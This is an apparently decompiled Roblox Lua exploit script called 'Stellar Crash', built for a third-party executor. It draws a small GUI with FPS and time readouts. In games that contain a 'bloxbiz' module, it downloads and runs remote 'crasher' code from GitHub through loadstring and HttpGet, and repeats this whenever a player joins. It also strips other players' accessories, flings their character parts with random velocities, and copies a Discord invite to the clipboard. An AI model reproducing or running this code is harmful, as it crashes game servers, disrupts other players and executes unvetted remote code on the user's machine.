
local _Players = game:GetService('Players')
local _RunService = game:GetService('RunService')
local _StarterGui = game:GetService('StarterGui')
local _ReplicatedStorage = game:GetService('ReplicatedStorage')

game:GetService('UserInputService')

local _TweenService = game:GetService('TweenService')
local v6 = Color3.fromRGB(40, 40, 40)
local v7 = Color3.fromRGB(255, 255, 255)
local v8 = Color3.fromRGB(0, 0, 0)
local v9 = 0.5
local v10 = UDim.new(0, 4)
local v11 = UDim.new(0, 4)
local u12 = 4499400560
local u13 = false
local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'crashscript'
_ScreenGui.Parent = game.CoreGui

local _Frame = Instance.new('Frame')

_Frame.Name = 'MainFrame'
_Frame.BackgroundColor3 = v6
_Frame.BackgroundTransparency = v9
_Frame.BorderColor3 = v8
_Frame.BorderMode = Enum.BorderMode.Inset
_Frame.BorderSizePixel = 1
_Frame.Position = UDim2.new(0.1, 0, 0.1, 0)
_Frame.Size = UDim2.new(0, 250, 0, 250)
_Frame.Active = true
_Frame.Draggable = true
_Frame.Parent = _ScreenGui

local _TextButton = Instance.new('TextButton')

_TextButton.Name = 'ToggleButton'
_TextButton.BackgroundColor3 = v6
_TextButton.BackgroundTransparency = v9
_TextButton.BorderColor3 = v8
_TextButton.BorderSizePixel = 1
_TextButton.Position = UDim2.new(1, -20, 0, 0)
_TextButton.Size = UDim2.new(0, 20, 0, 20)
_TextButton.Font = Enum.Font.SourceSans
_TextButton.Text = 'X'
_TextButton.TextColor3 = v7
_TextButton.Parent = _Frame

local _ScreenGui2 = Instance.new('ScreenGui')

_ScreenGui2.Name = 'ReopenGui'
_ScreenGui2.ResetOnSpawn = false
_ScreenGui2.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')

local _TextButton2 = Instance.new('TextButton')

_TextButton2.Name = 'ReopenButton'
_TextButton2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.BackgroundTransparency = 0.2
_TextButton2.BorderSizePixel = 0
_TextButton2.Position = UDim2.new(0.5, -25, 0.5, -25)
_TextButton2.Size = UDim2.new(0, 50, 0, 50)
_TextButton2.Font = Enum.Font.Arcade
_TextButton2.Text = 'Open'
_TextButton2.TextSize = 18
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.Visible = false
_TextButton2.Parent = _ScreenGui2

local _UICorner = Instance.new('UICorner')

_UICorner.CornerRadius = UDim.new(0.5, 0)
_UICorner.Parent = _TextButton2

local u20 = nil
local u21 = nil
local u22 = nil
local u23 = nil

local function u26(p24)
    local v25 = p24.Position - u22

    _TextButton2.Position = UDim2.new(u23.X.Scale, u23.X.Offset + v25.X, u23.Y.Scale, u23.Y.Offset + v25.Y)
end

_TextButton2.InputBegan:Connect(function(p27)
    if p27.UserInputType == Enum.UserInputType.MouseButton1 or p27.UserInputType == Enum.UserInputType.Touch then
        u20 = true
        u22 = p27.Position
        u23 = _TextButton2.Position

        p27.Changed:Connect(function()
            if p27.UserInputState == Enum.UserInputState.End then
                u20 = false
            end
        end)
    end
end)
_TextButton2.InputChanged:Connect(function(p28)
    if p28.UserInputType == Enum.UserInputType.MouseMovement or p28.UserInputType == Enum.UserInputType.Touch then
        u21 = p28
    end
end)
game:GetService('UserInputService').InputChanged:Connect(function(p29)
    if u20 and p29 == u21 then
        u26(p29)
    end
end)

local _TextLabel = Instance.new('TextLabel')

_TextLabel.Name = 'FPSLabel'
_TextLabel.BackgroundColor3 = v6
_TextLabel.BackgroundTransparency = v9
_TextLabel.Position = UDim2.new(0.05, 0, 0.05, 0)
_TextLabel.Size = UDim2.new(0.9, 0, 0, 20)
_TextLabel.Font = Enum.Font.SourceSansBold
_TextLabel.Text = 'FPS: 0'
_TextLabel.TextColor3 = v7
_TextLabel.TextSize = 18
_TextLabel.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel.Parent = _Frame

local _TextLabel2 = Instance.new('TextLabel')

_TextLabel2.Name = 'ServerTimeLabel'
_TextLabel2.BackgroundColor3 = v6
_TextLabel2.BackgroundTransparency = v9
_TextLabel2.Position = UDim2.new(0.05, 0, 0.15, 0)
_TextLabel2.Size = UDim2.new(0.9, 0, 0, 20)
_TextLabel2.Font = Enum.Font.SourceSansBold
_TextLabel2.Text = 'Server Time: '
_TextLabel2.TextColor3 = v7
_TextLabel2.TextSize = 18
_TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel2.Parent = _Frame

local _TextLabel3 = Instance.new('TextLabel')

_TextLabel3.Name = 'LocalTimeLabel'
_TextLabel3.BackgroundColor3 = v6
_TextLabel3.BackgroundTransparency = v9
_TextLabel3.Position = UDim2.new(0.05, 0, 0.25, 0)
_TextLabel3.Size = UDim2.new(0.9, 0, 0, 20)
_TextLabel3.Font = Enum.Font.SourceSansBold
_TextLabel3.Text = 'Local Time: '
_TextLabel3.TextColor3 = v7
_TextLabel3.TextSize = 18
_TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel3.Parent = _Frame

local _TextLabel4 = Instance.new('TextLabel')

_TextLabel4.Name = 'PlayerNameLabel'
_TextLabel4.BackgroundColor3 = v6
_TextLabel4.BackgroundTransparency = v9
_TextLabel4.Position = UDim2.new(0.05, 0, 0.35, 0)
_TextLabel4.Size = UDim2.new(0.9, 0, 0, 20)
_TextLabel4.Font = Enum.Font.SourceSansBold
_TextLabel4.Text = 'Player: '
_TextLabel4.TextColor3 = v7
_TextLabel4.TextSize = 18
_TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel4.Parent = _Frame

local _TextLabel5 = Instance.new('TextLabel')

_TextLabel5.Name = 'PlayerCountLabel'
_TextLabel5.BackgroundColor3 = v6
_TextLabel5.BackgroundTransparency = v9
_TextLabel5.Position = UDim2.new(0.05, 0, 0.45, 0)
_TextLabel5.Size = UDim2.new(0.9, 0, 0, 20)
_TextLabel5.Font = Enum.Font.SourceSansBold
_TextLabel5.Text = 'Players: '
_TextLabel5.TextColor3 = v7
_TextLabel5.TextSize = 18
_TextLabel5.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel5.Parent = _Frame

local _TextButton3 = Instance.new('TextButton')

_TextButton3.Name = 'CopyLinkButton'
_TextButton3.BackgroundColor3 = v6
_TextButton3.BackgroundTransparency = v9
_TextButton3.BorderColor3 = v8
_TextButton3.BorderSizePixel = 1
_TextButton3.Position = UDim2.new(0.05, 0, 0.6, 0)
_TextButton3.Size = UDim2.new(0.9, 0, 0, 30)
_TextButton3.Font = Enum.Font.SourceSansBold
_TextButton3.Text = 'Copy Link'
_TextButton3.TextColor3 = v7
_TextButton3.TextSize = 18
_TextButton3.Parent = _Frame

local _TextButton4 = Instance.new('TextButton')

_TextButton4.Name = 'AutoWalkToggle'
_TextButton4.BackgroundColor3 = v6
_TextButton4.BackgroundTransparency = v9
_TextButton4.BorderColor3 = v8
_TextButton4.BorderSizePixel = 1
_TextButton4.Position = UDim2.new(0.05, 0, 0.75, 0)
_TextButton4.Size = UDim2.new(0.9, 0, 0, 30)
_TextButton4.Font = Enum.Font.SourceSansBold
_TextButton4.Text = 'Auto Walk: OFF'
_TextButton4.TextColor3 = v7
_TextButton4.TextSize = 18
_TextButton4.Parent = _Frame

local function v40(p37, p38)
    local _UICorner2 = Instance.new('UICorner')

    _UICorner2.CornerRadius = p38
    _UICorner2.Parent = p37
end

v40(_Frame, v10)
v40(_TextButton, v11)
v40(_TextButton3, v11)
v40(_TextButton4, v11)
v40(_TextButton2, v11)

local u41 = 0

local function v42()
    u41 = u41 + 0.001

    if u41 > 1 then
        u41 = 0
    end

    _Frame.BackgroundColor3 = Color3.fromHSV(u41, 1, 1)
    _TextButton2.BackgroundColor3 = Color3.fromHSV(u41, 1, 1)
end

_RunService.RenderStepped:Connect(v42)

local u43 = true

_TextButton.MouseButton1Click:Connect(function()
    u43 = not u43

    local v44 = {}

    if u43 then
        v44.Position = UDim2.new(0.1, 0, 0.1, 0)
        _TextButton2.Visible = false
    else
        v44.Position = UDim2.new(0.1, 0, 1, _Frame.AbsoluteSize.Y)
        _TextButton2.Visible = true
    end

    _TweenService:Create(_Frame, TweenInfo.new(0.5, Enum.EasingStyle.Quint), v44):Play()
end)
_TextButton2.MouseButton1Click:Connect(function()
    u43 = true
    _TextButton2.Visible = false

    local v45 = {
        Position = UDim2.new(0.1, 0, 0.1, 0),
    }

    _TweenService:Create(_Frame, TweenInfo.new(0.5, Enum.EasingStyle.Quint), v45):Play()
end)

local u46 = 0
local u47 = tick()

_RunService.RenderStepped:Connect(function()
    u46 = u46 + 1

    if tick() - u47 >= 0.1 then
        local v48 = u46 / (tick() - u47)

        u46 = 0
        u47 = tick()
        _TextLabel.Text = 'FPS: ' .. math.floor(v48)
    end
end)

local function v51()
    local _t = os.date('!*t')
    local _t2 = os.date('*t')

    _TextLabel2.Text = 'Server Time: ' .. _t.hour .. ':' .. _t.min .. ':' .. _t.sec .. ' ' .. _t.month .. '/' .. _t.day .. '/' .. _t.year
    _TextLabel3.Text = 'Local Time: ' .. _t2.hour .. ':' .. _t2.min .. ':' .. _t2.sec .. ' ' .. _t2.month .. '/' .. _t2.day .. '/' .. _t2.year
end
local function v52()
    _TextLabel5.Text = 'Players: ' .. #_Players:GetPlayers()
end
local function v53()
    _TextLabel4.Text = 'Player: ' .. _Players.LocalPlayer.DisplayName
end

v51()
v52()
v53()
_RunService.Heartbeat:Connect(v51)
_Players.PlayerAdded:Connect(v52)
_Players.PlayerRemoving:Connect(v52)
_Players.LocalPlayer:GetPropertyChangedSignal('DisplayName'):Connect(v53)

local function v55()
    setclipboard('https://discord.gg/ZRVt8Cbh')

    local _Sound = Instance.new('Sound')

    _Sound.SoundId = 'rbxassetid://4499400560 ' .. u12
    _Sound.Parent = _TextButton3
    _Sound.PlayOnRemove = true

    _Sound:Destroy()
    _StarterGui:SetCore('SendNotification', {
        Title = 'Discord Copied!',
        Text = 'The link has been copied to your clipboard.',
        Duration = 3,
    })
end

_TextButton3.MouseButton1Click:Connect(v55)

if (function()
    local v56 = _ReplicatedStorage
    local v57, v58, v59 = ipairs(v56:GetDescendants())

    while true do
        local v60

        v59, v60 = v57(v58, v59)

        if v59 == nil then
            break
        end
        if v60.Name:lower():find('bloxbiz') then
            return true
        end
    end

    return false
end)() then
    local v61 = _StarterGui

    _StarterGui.SetCore(v61, 'SendNotification', {
        Title = 'Game Supported',
        Text = 'This game is supported. Stellar Crash is initializing...',
        Duration = 5,
    })

    local function u72()
        local v62 = _Players
        local v63, v64, v65 = pairs(v62:GetPlayers())

        while true do
            local v66

            v65, v66 = v63(v64, v65)

            if v65 == nil then
                break
            end

            local _Character = v66.Character

            if _Character then
                local v68, v69, v70 = pairs(_Character:GetDescendants())

                while true do
                    local v71

                    v70, v71 = v68(v69, v70)

                    if v70 == nil then
                        break
                    end
                    if v71:IsA('Accessory') or v71:IsA('Hat') then
                        v71:Destroy()
                    end
                end
            end
        end
    end
    local function u83()
        local v73 = _Players
        local v74, v75, v76 = pairs(v73:GetPlayers())

        while true do
            local v77

            v76, v77 = v74(v75, v76)

            if v76 == nil then
                break
            end

            local _Character2 = v77.Character

            if _Character2 then
                local v79, v80, v81 = pairs(_Character2:GetDescendants())

                while true do
                    local v82

                    v81, v82 = v79(v80, v81)

                    if v81 == nil then
                        break
                    end
                    if v82:IsA('BasePart') then
                        v82.Velocity = Vector3.new(math.random(-50, 50), math.random(-50, 50), math.random(-50, 50))
                        v82.RotVelocity = Vector3.new(math.random(-50, 50), math.random(-50, 50), math.random(-50, 50))
                    end
                end
            end
        end
    end

    local u84 = {
        'https://raw.githubusercontent.com/stellar-dv/stellar/refs/heads/main/semiuvcrasher.txt',
        'https://raw.githubusercontent.com/stellar-dv/stellar/refs/heads/main/c.txt',
    }
    local u85 = 1

    local function u86()
        local _, _ = pcall(function()
            loadstring(game:HttpGet(u84[u85]))()
        end)

        u85 = u85 == 1 and 2 or 1
    end

    local v87 = _StarterGui

    _StarterGui.SetCore(v87, 'SendNotification', {
        Title = 'Stellar Crash Initialized',
        Text = 'The crash script has been executed for the first time.',
        Duration = 5,
    })
    u86()
    _Players.PlayerAdded:Connect(function(p88)
        _StarterGui:SetCore('SendNotification', {
            Title = 'New Player Joined',
            Text = p88.Name .. ' joined the game. Refreshing Stellar Crash.',
            Duration = 5,
        })
        wait(2)
        u86()
        p88.CharacterAdded:Connect(function()
            _StarterGui:SetCore('SendNotification', {
                Title = 'Accessories Removed',
                Text = 'All accessories have been removed for ' .. p88.Name .. '.',
                Duration = 5,
            })
            u72()
        end)
    end)
    _RunService.RenderStepped:Connect(function()
        u46 = u46 + 1

        if tick() - u47 >= 0.1 then
            local v89 = u46 / (tick() - u47)

            u46 = 0
            u47 = tick()
            _TextLabel.Text = 'FPS: ' .. math.floor(v89)

            if v89 < 20 then
                _StarterGui:SetCore('SendNotification', {
                    Title = 'Low FPS Detected',
                    Text = 'FPS dropped below 20. Accessories removed.',
                    Duration = 5,
                })
                u72()
                u83()
            end
        end
    end)

    local function u91()
        while u13 do
            local _Humanoid = _Players.LocalPlayer.Character:FindFirstChildOfClass('Humanoid')

            if _Humanoid then
                _Humanoid:MoveTo(_Players.LocalPlayer.Character.HumanoidRootPart.Position + Vector3.new(math.random(-50, 50), 0, math.random(-50, 50)))
                wait(0.1)
            end

            _RunService.Heartbeat:Wait()
        end
    end

    _TextButton4.MouseButton1Click:Connect(function()
        u13 = not u13
        _TextButton4.Text = 'Auto Walk: ' .. (u13 and 'ON' or 'OFF')

        if u13 then
            u91()
        else
            local _Humanoid2 = _Players.LocalPlayer.Character:FindFirstChildOfClass('Humanoid')

            if _Humanoid2 then
                _Humanoid2:MoveTo(_Players.LocalPlayer.Character.HumanoidRootPart.Position)
            end
        end
    end)
else
    local v93 = _StarterGui

    _StarterGui.SetCore(v93, 'SendNotification', {
        Title = 'Unsupported Game',
        Text = 'This game is not supported. Script execution halted.',
        Duration = 5,
    })
end
